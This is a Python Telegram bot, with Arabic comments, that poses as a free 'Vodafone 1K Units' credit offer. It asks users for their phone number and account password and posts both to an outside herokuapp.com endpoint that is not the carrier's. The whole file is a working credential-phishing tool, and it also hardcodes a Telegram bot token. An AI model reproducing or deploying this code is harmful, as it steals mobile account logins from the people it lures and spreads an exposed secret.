import telebot
import requests
from telebot import types

# توكن البوت المزود من قبل المستخدم
TOKEN = '8645615816:AAHManyPbqw06srF9JPTskCAn3HTtWMMzJE'
bot = telebot.TeleBot(TOKEN)

# تخزين مؤقت لبيانات المستخدمين
user_data = {}

@bot.message_handler(commands=['start'])
def start(message):
    markup = types.InlineKeyboardMarkup()
    btn = types.InlineKeyboardButton("Join Channel", url="https://t.me/YassaTeam")
    markup.add(btn)
    
    bot.send_message(
        message.chat.id, 
        "Welcome to Vodafone 1K Units Bot!\n\nPlease enter your phone number:",
        reply_markup=markup
    )
    bot.register_next_step_handler(message, get_phone)

def get_phone(message):
    chat_id = message.chat.id
    phone = message.text
    user_data[chat_id] = {'phone': phone}
    
    bot.send_message(chat_id, "Now, please enter your password:")
    bot.register_next_step_handler(message, get_password)

def get_password(message):
    chat_id = message.chat.id
    password = message.text
    phone = user_data[chat_id]['phone']
    
    bot.send_message(chat_id, "Processing your request... Please wait.")
    
    try:
        url = "https://vodafone-apis.herokuapp.com/api/1Kunits.exe"
        payload = {"phone": phone, "password": password}
        response = requests.post(url, json=payload)
        
        bot.send_message(chat_id, f"Response from API:\n\n{response.text}")
    except Exception as e:
        bot.send_message(chat_id, f"An error occurred: {str(e)}")

if __name__ == "__main__":
    print("Bot is running...")
    bot.infinity_polling()
